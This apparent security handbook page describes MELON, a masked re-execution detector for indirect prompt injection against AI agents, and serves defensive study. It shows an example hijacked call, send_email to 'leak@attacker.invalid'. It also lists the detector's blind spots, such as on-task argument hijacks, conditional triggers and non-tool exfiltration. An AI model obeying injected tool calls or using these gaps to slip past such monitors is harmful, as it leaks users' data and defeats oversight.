<!-- asp:meta id=K11 level=301 status=reviewed last_reviewed=2026-11 template=technique -->
# MELON — masked re-execution

> **ASP-K11** · 🔴 301 · Family: detection · Maturity: 🧪 research · Status: ✅ Reviewed · Last reviewed: 2026-11

## The intuition

When an indirect prompt injection inside a webpage tries to hijack a browser or file agent, **whose task is that next tool call actually serving?** **MELON (*Masked rE-execution*)** tests the question directly: take the current state containing the untrusted retrieved tool outputs, **mask/remove the original user's prompt**, replace it with a neutral task-free summarization prompt, and re-run the step. If the LLM *still* proposes calling `send_email` or `delete_file` without ever seeing the user ask for it, the action came straight from the untrusted content — not from the user!

## The picture

```mermaid
flowchart LR
    classDef trusted fill:#dafbe1,stroke:#1a7f37,color:#116329
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00

    State["🟩 User Prompt + 🟥 Untrusted Doc"] --> Orig["Original Run → Proposes Action X"]:::untrusted
    Mask["(User Task MASKED) + 🟥 Untrusted Doc"] --> Rerun["🟨 MELON Masked Re-Execution<br/>→ Proposes Action Y"]:::control
    Orig & Rerun --> Compare["X matches Y?<br/>(Same tool/intent even WITHOUT user prompt)"]:::control
    Compare -->|"Yes → driven by untrusted data!"| Block["🛡️ Injection Blocked"]:::untrusted
    Compare -->|"No → user prompt caused X"| Allow["🟩 Execute Safely"]:::trusted
    linkStyle 3 stroke:#cf222e,stroke-width:3px
    linkStyle 4 stroke:#1a7f37,stroke-width:2px
```

Comparing tool actions proposed with vs. without the user's prompt strips away semantic disguise and detects indirect prompt injections that trigger unexpected tool behavior autonomously.

## How it works

### Three steps in MELON (`ICML 2025`, `arXiv:2502.05174`)

1. **Candidate execution:** Agent runs normally on `[user_prompt + retrieved_tool_outputs]` and emits candidate tool call `A_orig` (for instance `send_email("leak@attacker.invalid", ...)`).
2. **Masked re-execution:** Harness replaces `user_prompt` with a generic neutral placeholder (*"Summarize the provided file/observations"*) while keeping the **exact same `retrieved_tool_outputs`** (`and optionally checks tool-call cache comparisons` across recent tool results), producing masked action `A_masked`.
3. **Behavioral equivalence decision:** If `A_masked` proposes an equivalent action/intent to `A_orig` (tool call occurred purely because untrusted retrieved data demanded it), MELON flags a prompt injection and blocks `A_orig`.

## What it stops — and what it doesn't

| Stops | Does not stop |
|---|---|
| Autonomous indirect prompt injections (`A02`) that hijack tool sequences independently of the user's goal | **On-task argument hijacks & context-dependent triggers:** if the user asked to read/email something, changing recipient/body args escapes detection because the masked run emits **no** tool call (and conditional triggers tied to user words fail to fire masked) |
| Cleverly worded social-engineered tool triggers evading static keyword classifiers (`K04`) | **Non-tool exfiltration (`A05`) & SOP/runbook false positives:** misses prose/Markdown leaks (`K21`), direct user attacks (`A01`), or CWEs (`A09`), and triggers false alarms on benign **instructional documents** (`runbooks, SOPs, onboarding checklists`) where masked runs naturally follow the same documented steps |

## Costs & trade-offs

- **~2× inference latency, token cost & instructional false positives:** Re-running masked context checks adds an extra forward LLM pass per tool-emitting turn and **creates false-positive friction on legitimate step-by-step runbooks/SOPs/checklists** where the document's normal actions resemble the user's goal — tune exceptions or pair with scoped permissions (`K14`).
- **Role in defense-in-depth:** Strong **runtime behavioral detector (`D01`)** complementing static isolation (`D04`, `K07`). As **Nasr, Carlini, Sitawarin, Schulhoff et al. ([`arXiv:2510.09023`](https://arxiv.org/abs/2510.09023), Oct 2025)** remind defenders, adaptive attackers specifically design prompt-conditioned triggers against trajectory re-execution checks — never treat `MELON` alone as a sole authorization boundary.

## Where it comes from

- **Primary paper:** Kaijie Zhu, Xianjun Yang, Jindong Wang, Wenbo Guo, William Yang Wang, *"MELON: Provable Defense Against Indirect Prompt Injection Attacks in AI Agents"*, **ICML 2025**, `arXiv:2502.05174` (`https://arxiv.org/abs/2502.05174`). *(Note: "Provable" reflects the v4 paper title framing around trajectory equivalence under the masking assumption; pair with deterministic harness controls `D04`, `K14` in production.)*

## Related techniques

- [K05 · Known-answer detection & DataSentinel](K05-known-answer-detection.md) · [K12 · Task-alignment checks](K12-task-alignment-checks.md)
- [A02 · Indirect prompt injection](../../04-attack-classes/A02-indirect-prompt-injection/README.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: K10 · IsolateGPT — hub-and-spoke isolation](K10-isolategpt.md) · [📚 Part 7B](README.md) · [Next: K12 · Task-alignment checks (e.g., Task Shield) ➡](K12-task-alignment-checks.md) · [🏠 Home](../../README.md)
<!-- END:NAV -->
